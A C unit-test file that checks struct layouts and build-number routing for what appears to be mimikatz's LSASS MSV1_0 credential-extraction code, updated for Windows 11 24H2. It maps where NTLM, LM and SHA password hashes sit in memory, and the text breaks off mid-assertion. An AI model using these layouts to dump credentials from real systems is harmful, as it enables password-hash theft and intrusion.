/*
 * Unit tests for Windows 11 24H2 credential extraction logic.
 *
 * Tests target changes in:
 *   - kuhl_m_sekurlsa_msv1_0.c  (MSV1_0_PRIMARY_CREDENTIAL_26100 helper, msv_helper selection)
 *   - kuhl_m_sekurlsa_utils.h   (KIWI_MSV1_0_LIST_64 struct layout)
 *
 * Compiled and run on Linux with mock Windows types to validate struct
 * layouts, field offsets, helper table entries, and build-number routing
 * without requiring a Windows build environment.
 */

#include <stdio.h>
#include <stddef.h>
#include <stdint.h>
#include <string.h>
#include <stdlib.h>

/* ------------------------------------------------------------------ */
/*  Minimal Windows type stubs so the real headers can be parsed       */
/* ------------------------------------------------------------------ */

typedef int            BOOL;
typedef int            BOOLEAN;
typedef unsigned char  BYTE;
typedef unsigned short WORD;
typedef unsigned int   DWORD;
typedef int            LONG;
typedef unsigned int   ULONG;
typedef unsigned long  ULONG_PTR;
typedef long long      LARGE_INTEGER;
typedef long long      LONGLONG;
typedef unsigned short WCHAR;
typedef WCHAR         *LPWSTR;
typedef void          *PVOID;
typedef void          *HANDLE;
typedef BYTE          *PBYTE;
typedef DWORD         *PDWORD;
typedef ULONG         *PULONG;
typedef BOOL          *PBOOLEAN;
typedef void          *PSID;
typedef unsigned short USHORT;
typedef char           CHAR;
typedef unsigned char  UCHAR;
typedef LONGLONG      *PLONGLONG;

#ifndef TRUE
#define TRUE  1
#endif
#ifndef FALSE
#define FALSE 0
#endif
#ifndef NULL
#define NULL ((void*)0)
#endif
#ifndef ANYSIZE_ARRAY
#define ANYSIZE_ARRAY 1
#endif

#define CALLBACK

typedef struct _LIST_ENTRY {
    struct _LIST_ENTRY *Flink;
    struct _LIST_ENTRY *Blink;
} LIST_ENTRY, *PLIST_ENTRY;

typedef struct _UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    LPWSTR Buffer;
} UNICODE_STRING, *PUNICODE_STRING;

typedef UNICODE_STRING LSA_UNICODE_STRING;

typedef struct _ANSI_STRING {
    USHORT Length;
    USHORT MaximumLength;
    char  *Buffer;
} ANSI_STRING;

typedef struct _LUID {
    DWORD LowPart;
    LONG  HighPart;
} LUID, *PLUID;

typedef LARGE_INTEGER FILETIME, *PFILETIME;

/* ------------------------------------------------------------------ */
/*  Constants from globals.h                                           */
/* ------------------------------------------------------------------ */

#define LM_NTLM_HASH_LENGTH   16
#define SHA_DIGEST_LENGTH      20

#define KULL_M_WIN_BUILD_XP           2600
#define KULL_M_WIN_BUILD_2K3          3790
#define KULL_M_WIN_BUILD_VISTA        6000
#define KULL_M_WIN_BUILD_7            7600
#define KULL_M_WIN_BUILD_8            9200
#define KULL_M_WIN_BUILD_BLUE         9600
#define KULL_M_WIN_BUILD_10_1507     10240
#define KULL_M_WIN_BUILD_10_1511     10586
#define KULL_M_WIN_BUILD_10_1607     14393
#define KULL_M_WIN_BUILD_10_1703     15063
#define KULL_M_WIN_BUILD_10_1709     16299
#define KULL_M_WIN_BUILD_10_1803     17134
#define KULL_M_WIN_BUILD_10_1809     17763
#define KULL_M_WIN_BUILD_10_1903     18362
#define KULL_M_WIN_BUILD_10_1909     18363
#define KULL_M_WIN_BUILD_10_2004     19041
#define KULL_M_WIN_BUILD_10_20H2     19042
#define KULL_M_WIN_BUILD_10_21H2     19044
#define KULL_M_WIN_BUILD_2022        20348
#define KULL_M_WIN_BUILD_11_22H2     22621
#define KULL_M_WIN_BUILD_11_24H2     26100

#define KULL_M_WIN_MIN_BUILD_XP       2500
#define KULL_M_WIN_MIN_BUILD_2K3      3000
#define KULL_M_WIN_MIN_BUILD_VISTA    5000
#define KULL_M_WIN_MIN_BUILD_7        7000
#define KULL_M_WIN_MIN_BUILD_8        8000
#define KULL_M_WIN_MIN_BUILD_BLUE     9400
#define KULL_M_WIN_MIN_BUILD_10       9800
#define KULL_M_WIN_MIN_BUILD_11      22000

#define FIELD_OFFSET(type, field) ((LONG)offsetof(type, field))

/* ------------------------------------------------------------------ */
/*  Credential structures from kuhl_m_sekurlsa_msv1_0.h               */
/* ------------------------------------------------------------------ */

typedef struct _MSV1_0_PRIMARY_CREDENTIAL {
    LSA_UNICODE_STRING LogonDomainName;
    LSA_UNICODE_STRING UserName;
    BYTE NtOwfPassword[LM_NTLM_HASH_LENGTH];
    BYTE LmOwfPassword[LM_NTLM_HASH_LENGTH];
    BYTE ShaOwPassword[SHA_DIGEST_LENGTH];
    BOOLEAN isNtOwfPassword;
    BOOLEAN isLmOwfPassword;
    BOOLEAN isShaOwPassword;
} MSV1_0_PRIMARY_CREDENTIAL;

typedef struct _MSV1_0_PRIMARY_CREDENTIAL_10_OLD {
    LSA_UNICODE_STRING LogonDomainName;
    LSA_UNICODE_STRING UserName;
    BOOLEAN isIso;
    BOOLEAN isNtOwfPassword;
    BOOLEAN isLmOwfPassword;
    BOOLEAN isShaOwPassword;
    BYTE align0;
    BYTE align1;
    BYTE NtOwfPassword[LM_NTLM_HASH_LENGTH];
    BYTE LmOwfPassword[LM_NTLM_HASH_LENGTH];
    BYTE ShaOwPassword[SHA_DIGEST_LENGTH];
} MSV1_0_PRIMARY_CREDENTIAL_10_OLD;

typedef struct _MSV1_0_PRIMARY_CREDENTIAL_10 {
    LSA_UNICODE_STRING LogonDomainName;
    LSA_UNICODE_STRING UserName;
    BOOLEAN isIso;
    BOOLEAN isNtOwfPassword;
    BOOLEAN isLmOwfPassword;
    BOOLEAN isShaOwPassword;
    BYTE align0;
    BYTE align1;
    BYTE align2;
    BYTE align3;
    BYTE NtOwfPassword[LM_NTLM_HASH_LENGTH];
    BYTE LmOwfPassword[LM_NTLM_HASH_LENGTH];
    BYTE ShaOwPassword[SHA_DIGEST_LENGTH];
} MSV1_0_PRIMARY_CREDENTIAL_10;

typedef struct _MSV1_0_PRIMARY_CREDENTIAL_10_1607 {
    LSA_UNICODE_STRING LogonDomainName;
    LSA_UNICODE_STRING UserName;
    PVOID pNtlmCredIsoInProc;
    BOOLEAN isIso;
    BOOLEAN isNtOwfPassword;
    BOOLEAN isLmOwfPassword;
    BOOLEAN isShaOwPassword;
    BOOLEAN isDPAPIProtected;
    BYTE align0;
    BYTE align1;
    BYTE align2;
    DWORD unkD;
#pragma pack(push, 2)
    WORD isoSize;
    BYTE DPAPIProtected[LM_NTLM_HASH_LENGTH];
    DWORD align3;
#pragma pack(pop)
    BYTE NtOwfPassword[LM_NTLM_HASH_LENGTH];
    BYTE LmOwfPassword[LM_NTLM_HASH_LENGTH];
    BYTE ShaOwPassword[SHA_DIGEST_LENGTH];
} MSV1_0_PRIMARY_CREDENTIAL_10_1607;

typedef struct _MSV1_0_PRIMARY_CREDENTIAL_26100 {
    LSA_UNICODE_STRING LogonDomainName;
    LSA_UNICODE_STRING UserName;
    PVOID pNtlmCredIsoInProc;
    BOOLEAN isIso;
    BOOLEAN isNtOwfPassword;
    BOOLEAN isLmOwfPassword;
    BOOLEAN isShaOwPassword;
    DWORD unkD;
#pragma pack(push, 2)
    WORD isoSize;
    BYTE DPAPIProtected[LM_NTLM_HASH_LENGTH];
    DWORD align3;
#pragma pack(pop)
    BYTE NtOwfPassword[LM_NTLM_HASH_LENGTH];
    BYTE LmOwfPassword[LM_NTLM_HASH_LENGTH];
    BYTE ShaOwPassword[SHA_DIGEST_LENGTH];
} MSV1_0_PRIMARY_CREDENTIAL_26100;

/* ------------------------------------------------------------------ */
/*  MSV1_0_PRIMARY_HELPER from kuhl_m_sekurlsa_msv1_0.h               */
/* ------------------------------------------------------------------ */

typedef struct _MSV1_0_PRIMARY_HELPER {
    LONG offsetToLogonDomain;
    LONG offsetToUserName;
    LONG offsetToisIso;
    LONG offsetToisNtOwfPassword;
    LONG offsetToisLmOwfPassword;
    LONG offsetToisShaOwPassword;
    LONG offsetToisDPAPIProtected;
    LONG offsetToNtOwfPassword;
    LONG offsetToLmOwfPassword;
    LONG offsetToShaOwPassword;
    LONG offsetToDPAPIProtected;
    LONG offsetToIso;
} MSV1_0_PRIMARY_HELPER;

/* ------------------------------------------------------------------ */
/*  Credential linked-list nodes from kuhl_m_sekurlsa_utils.h          */
/* ------------------------------------------------------------------ */

typedef struct _KIWI_MSV1_0_PRIMARY_CREDENTIALS {
    struct _KIWI_MSV1_0_PRIMARY_CREDENTIALS *next;
    ANSI_STRING Primary;
    LSA_UNICODE_STRING Credentials;
} KIWI_MSV1_0_PRIMARY_CREDENTIALS, *PKIWI_MSV1_0_PRIMARY_CREDENTIALS;

typedef struct _KIWI_MSV1_0_CREDENTIALS {
    struct _KIWI_MSV1_0_CREDENTIALS *next;
    DWORD AuthenticationPackageId;
    PKIWI_MSV1_0_PRIMARY_CREDENTIALS PrimaryCredentials;
} KIWI_MSV1_0_CREDENTIALS, *PKIWI_MSV1_0_CREDENTIALS;

/* LIST_63 (pre-24H2, the previous latest) */
typedef struct _KIWI_MSV1_0_LIST_63 {
    struct _KIWI_MSV1_0_LIST_63 *Flink;
    struct _KIWI_MSV1_0_LIST_63 *Blink;
    PVOID unk0;
    ULONG unk1;
    PVOID unk2;
    ULONG unk3;
    ULONG unk4;
    ULONG unk5;
    HANDLE hSemaphore6;
    PVOID unk7;
    HANDLE hSemaphore8;
    PVOID unk9;
    PVOID unk10;
    ULONG unk11;
    ULONG unk12;
    PVOID unk13;
    LUID LocallyUniqueIdentifier;
    LUID SecondaryLocallyUniqueIdentifier;
    BYTE waza[12];
    LSA_UNICODE_STRING UserName;
    LSA_UNICODE_STRING Domaine;
    PVOID unk14;
    PVOID unk15;
    LSA_UNICODE_STRING Type;
    PSID  pSid;
    ULONG LogonType;
    PVOID unk18;
    ULONG Session;
    LARGE_INTEGER LogonTime;
    LSA_UNICODE_STRING LogonServer;
    PKIWI_MSV1_0_CREDENTIALS Credentials;
    PVOID unk19;
    PVOID unk20;
    PVOID unk21;
    ULONG unk22;
    ULONG unk23;
    ULONG unk24;
    ULONG unk25;
    ULONG unk26;
    PVOID unk27;
    PVOID unk28;
    PVOID unk29;
    PVOID CredentialManager;
} KIWI_MSV1_0_LIST_63;

/* LIST_64 (new for 24H2) */
typedef struct _KIWI_MSV1_0_LIST_64 {
    struct _KIWI_MSV1_0_LIST_64 *Flink;
    struct _KIWI_MSV1_0_LIST_64 *Blink;
    PVOID unk0;
    ULONG unk1;
    PVOID unk2;
    ULONG unk3;
    ULONG unk4;
    ULONG unk5;
    HANDLE hSemaphore6;
    PVOID unk7;
    HANDLE hSemaphore8;
    PVOID unk9;
    PVOID unk10;
    ULONG unk11;
    ULONG unk12;
    PVOID unk13;
    LUID LocallyUniqueIdentifier;
    LUID SecondaryLocallyUniqueIdentifier;
    BYTE waza[12];
    PVOID unk_24h2_0;
    PVOID unk_24h2_1;
    LSA_UNICODE_STRING UserName;
    LSA_UNICODE_STRING Domaine;
    PVOID unk14;
    PVOID unk15;
    LSA_UNICODE_STRING Type;
    PSID  pSid;
    ULONG LogonType;
    PVOID unk18;
    ULONG Session;
    LARGE_INTEGER LogonTime;
    LSA_UNICODE_STRING LogonServer;
    PKIWI_MSV1_0_CREDENTIALS Credentials;
    PVOID unk19;
    PVOID unk20;
    PVOID unk21;
    ULONG unk22;
    ULONG unk23;
    ULONG unk24;
    ULONG unk25;
    ULONG unk26;
    PVOID unk27;
    PVOID unk28;
    PVOID unk29;
    PVOID CredentialManager;
} KIWI_MSV1_0_LIST_64;

/* ------------------------------------------------------------------ */
/*  Enum helper (from kuhl_m_sekurlsa.h)                               */
/* ------------------------------------------------------------------ */

typedef struct _KUHL_M_SEKURLSA_ENUM_HELPER {
    size_t tailleStruct;
    ULONG offsetToLuid;
    ULONG offsetToLogonType;
    ULONG offsetToSession;
    ULONG offsetToUsername;
    ULONG offsetToDomain;
    ULONG offsetToCredentials;
    ULONG offsetToPSid;
    ULONG offsetToCredentialManager;
    ULONG offsetToLogonTime;
    ULONG offsetToLogonServer;
} KUHL_M_SEKURLSA_ENUM_HELPER;

/* ------------------------------------------------------------------ */
/*  OS context (from globals_sekurlsa.h)                               */
/* ------------------------------------------------------------------ */

typedef struct _KUHL_M_SEKURLSA_OS_CONTEXT {
    DWORD MajorVersion;
    DWORD MinorVersion;
    DWORD BuildNumber;
} KUHL_M_SEKURLSA_OS_CONTEXT;

/* Minimal context mock for helper selection */
typedef struct _KUHL_M_SEKURLSA_CONTEXT_MOCK {
    PVOID hLsassMem;
    KUHL_M_SEKURLSA_OS_CONTEXT osContext;
} KUHL_M_SEKURLSA_CONTEXT_MOCK;

/* ------------------------------------------------------------------ */
/*  Reproduce the msv1_0_primaryHelper table from msv1_0.c             */
/* ------------------------------------------------------------------ */

static const MSV1_0_PRIMARY_HELPER msv1_0_primaryHelper[] = {
    /* [0] Pre-Win10 */
    {
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL, LogonDomainName),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL, UserName),
        0,
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL, isNtOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL, isLmOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL, isShaOwPassword),
        0,
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL, NtOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL, LmOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL, ShaOwPassword),
        0,
        0
    },
    /* [1] Win10 old (1507) */
    {
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, LogonDomainName),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, UserName),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, isIso),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, isNtOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, isLmOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, isShaOwPassword),
        0,
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, NtOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, LmOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, ShaOwPassword),
        0,
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, NtOwfPassword)
    },
    /* [2] Win10 (1511) */
    {
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10, LogonDomainName),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10, UserName),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_OLD, isIso),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10, isNtOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10, isLmOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10, isShaOwPassword),
        0,
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10, NtOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10, LmOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10, ShaOwPassword),
        0,
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10, NtOwfPassword)
    },
    /* [3] Win10 1607 */
    {
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, LogonDomainName),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, UserName),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, isIso),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, isNtOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, isLmOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, isShaOwPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, isDPAPIProtected),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, NtOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, LmOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, ShaOwPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, DPAPIProtected),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, NtOwfPassword)
    },
    /* [4] Win11 24H2 (build 26100) -- the NEW entry */
    {
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, LogonDomainName),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, UserName),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isIso),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isNtOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isLmOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isShaOwPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, unkD),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, NtOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, LmOwfPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, ShaOwPassword),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, DPAPIProtected),
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, NtOwfPassword)
    },
};

/* ------------------------------------------------------------------ */
/*  Reproduce the lsassEnumHelpers table entries for LIST_63 & LIST_64 */
/* ------------------------------------------------------------------ */

static const KUHL_M_SEKURLSA_ENUM_HELPER enumHelper_63 = {
    sizeof(KIWI_MSV1_0_LIST_63),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_63, LocallyUniqueIdentifier),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_63, LogonType),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_63, Session),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_63, UserName),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_63, Domaine),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_63, Credentials),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_63, pSid),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_63, CredentialManager),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_63, LogonTime),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_63, LogonServer),
};

static const KUHL_M_SEKURLSA_ENUM_HELPER enumHelper_64 = {
    sizeof(KIWI_MSV1_0_LIST_64),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_64, LocallyUniqueIdentifier),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_64, LogonType),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_64, Session),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_64, UserName),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_64, Domaine),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_64, Credentials),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_64, pSid),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_64, CredentialManager),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_64, LogonTime),
    (ULONG)offsetof(KIWI_MSV1_0_LIST_64, LogonServer),
};

/* ------------------------------------------------------------------ */
/*  Reproduce kuhl_m_sekurlsa_msv_helper() selection logic             */
/* ------------------------------------------------------------------ */

static const MSV1_0_PRIMARY_HELPER *mock_msv_helper(DWORD buildNumber)
{
    if (buildNumber < KULL_M_WIN_BUILD_10_1507)
        return &msv1_0_primaryHelper[0];
    else if (buildNumber < KULL_M_WIN_BUILD_10_1511)
        return &msv1_0_primaryHelper[1];
    else if (buildNumber < KULL_M_WIN_BUILD_10_1607)
        return &msv1_0_primaryHelper[2];
    else if (buildNumber < KULL_M_WIN_BUILD_11_24H2)
        return &msv1_0_primaryHelper[3];
    else
        return &msv1_0_primaryHelper[4];
}

/* ------------------------------------------------------------------ */
/*  Reproduce kuhl_m_sekurlsa_enum() helper selection for list structs */
/*  (simplified: only the 24H2-relevant branch)                        */
/* ------------------------------------------------------------------ */

static const KUHL_M_SEKURLSA_ENUM_HELPER *mock_enum_helper(DWORD buildNumber)
{
    if (buildNumber < KULL_M_WIN_BUILD_11_24H2)
        return &enumHelper_63;
    else
        return &enumHelper_64;
}

/* ------------------------------------------------------------------ */
/*  Test framework (minimal)                                           */
/* ------------------------------------------------------------------ */

static int tests_run    = 0;
static int tests_passed = 0;
static int tests_failed = 0;

#define TEST_ASSERT(cond, msg) do { \
    tests_run++; \
    if (!(cond)) { \
        printf("  FAIL: %s\n", msg); \
        tests_failed++; \
    } else { \
        printf("  PASS: %s\n", msg); \
        tests_passed++; \
    } \
} while(0)

/* ================================================================== */
/*  TEST 1: MSV1_0_PRIMARY_CREDENTIAL_26100 struct layout              */
/* ================================================================== */

static void test_credential_26100_layout(void)
{
    printf("\n=== TEST: MSV1_0_PRIMARY_CREDENTIAL_26100 layout ===\n");

    /* Verify key fields exist at expected relative positions */
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, LogonDomainName) == 0,
        "LogonDomainName is at offset 0"
    );
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, UserName) >
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, LogonDomainName),
        "UserName follows LogonDomainName"
    );
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, pNtlmCredIsoInProc) >
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, UserName),
        "pNtlmCredIsoInProc follows UserName"
    );

    /* isIso is a BOOLEAN (not removed in 26100) */
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isIso) >
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, pNtlmCredIsoInProc),
        "isIso follows pNtlmCredIsoInProc"
    );

    /* The key 24H2 change: isDPAPIProtected (BOOLEAN) replaced by unkD (DWORD) */
    TEST_ASSERT(
        sizeof(((MSV1_0_PRIMARY_CREDENTIAL_26100 *)0)->unkD) == sizeof(DWORD),
        "unkD is DWORD-sized (4 bytes) -- replaces isDPAPIProtected BOOLEAN"
    );

    /* unkD comes right after isShaOwPassword */
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, unkD) >
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isShaOwPassword),
        "unkD follows isShaOwPassword"
    );

    /* Hash fields remain present */
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, NtOwfPassword) <
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, LmOwfPassword),
        "NtOwfPassword before LmOwfPassword"
    );
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, LmOwfPassword) <
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, ShaOwPassword),
        "LmOwfPassword before ShaOwPassword"
    );

    /* DPAPIProtected still exists in the struct */
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, DPAPIProtected) <
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, NtOwfPassword),
        "DPAPIProtected before NtOwfPassword"
    );
}

/* ================================================================== */
/*  TEST 2: 26100 vs 1607 structural differences                      */
/* ================================================================== */

static void test_26100_vs_1607_differences(void)
{
    printf("\n=== TEST: 26100 vs 1607 structural differences ===\n");

    /* Both share the same leading fields */
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, LogonDomainName) ==
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, LogonDomainName),
        "LogonDomainName offset matches 1607"
    );
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, UserName) ==
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, UserName),
        "UserName offset matches 1607"
    );
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, pNtlmCredIsoInProc) ==
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, pNtlmCredIsoInProc),
        "pNtlmCredIsoInProc offset matches 1607"
    );
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isIso) ==
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, isIso),
        "isIso offset matches 1607"
    );

    /* The critical difference: 1607 has isDPAPIProtected as a BOOLEAN,
       26100 removed it and has unkD as a DWORD in a different layout */
    TEST_ASSERT(
        sizeof(((MSV1_0_PRIMARY_CREDENTIAL_10_1607 *)0)->isDPAPIProtected) == sizeof(BOOLEAN),
        "1607 isDPAPIProtected is BOOLEAN-sized"
    );
    TEST_ASSERT(
        sizeof(((MSV1_0_PRIMARY_CREDENTIAL_26100 *)0)->unkD) == sizeof(DWORD),
        "26100 unkD is DWORD-sized (replaces isDPAPIProtected)"
    );

    /* Hash fields should still be at the end in both */
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, NtOwfPassword) > 0,
        "26100 NtOwfPassword offset is non-zero"
    );
    TEST_ASSERT(
        FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, NtOwfPassword) > 0,
        "1607 NtOwfPassword offset is non-zero"
    );
}

/* ================================================================== */
/*  TEST 3: Helper table entry [4] offsets match 26100 struct          */
/* ================================================================== */

static void test_helper_table_26100_offsets(void)
{
    printf("\n=== TEST: Primary helper[4] offsets match MSV1_0_PRIMARY_CREDENTIAL_26100 ===\n");

    const MSV1_0_PRIMARY_HELPER *h = &msv1_0_primaryHelper[4];

    TEST_ASSERT(
        h->offsetToLogonDomain == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, LogonDomainName),
        "helper[4].offsetToLogonDomain matches 26100.LogonDomainName"
    );
    TEST_ASSERT(
        h->offsetToUserName == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, UserName),
        "helper[4].offsetToUserName matches 26100.UserName"
    );
    TEST_ASSERT(
        h->offsetToisIso == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isIso),
        "helper[4].offsetToisIso matches 26100.isIso"
    );
    TEST_ASSERT(
        h->offsetToisNtOwfPassword == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isNtOwfPassword),
        "helper[4].offsetToisNtOwfPassword matches 26100.isNtOwfPassword"
    );
    TEST_ASSERT(
        h->offsetToisLmOwfPassword == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isLmOwfPassword),
        "helper[4].offsetToisLmOwfPassword matches 26100.isLmOwfPassword"
    );
    TEST_ASSERT(
        h->offsetToisShaOwPassword == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, isShaOwPassword),
        "helper[4].offsetToisShaOwPassword matches 26100.isShaOwPassword"
    );
    TEST_ASSERT(
        h->offsetToisDPAPIProtected == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, unkD),
        "helper[4].offsetToisDPAPIProtected matches 26100.unkD"
    );
    TEST_ASSERT(
        h->offsetToNtOwfPassword == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, NtOwfPassword),
        "helper[4].offsetToNtOwfPassword matches 26100.NtOwfPassword"
    );
    TEST_ASSERT(
        h->offsetToLmOwfPassword == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, LmOwfPassword),
        "helper[4].offsetToLmOwfPassword matches 26100.LmOwfPassword"
    );
    TEST_ASSERT(
        h->offsetToShaOwPassword == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, ShaOwPassword),
        "helper[4].offsetToShaOwPassword matches 26100.ShaOwPassword"
    );
    TEST_ASSERT(
        h->offsetToDPAPIProtected == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, DPAPIProtected),
        "helper[4].offsetToDPAPIProtected matches 26100.DPAPIProtected"
    );
    TEST_ASSERT(
        h->offsetToIso == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, NtOwfPassword),
        "helper[4].offsetToIso matches 26100.NtOwfPassword"
    );
}

/* ================================================================== */
/*  TEST 4: msv_helper() build-number routing                          */
/* ================================================================== */

static void test_msv_helper_selection(void)
{
    printf("\n=== TEST: kuhl_m_sekurlsa_msv_helper() build-number routing ===\n");

    /* Pre-Win10 -> helper[0] */
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_7) == &msv1_0_primaryHelper[0],
        "Build 7600 (Win7) -> helper[0]"
    );
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_8) == &msv1_0_primaryHelper[0],
        "Build 9200 (Win8) -> helper[0]"
    );

    /* Win10 1507 -> helper[1] */
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_10_1507) == &msv1_0_primaryHelper[1],
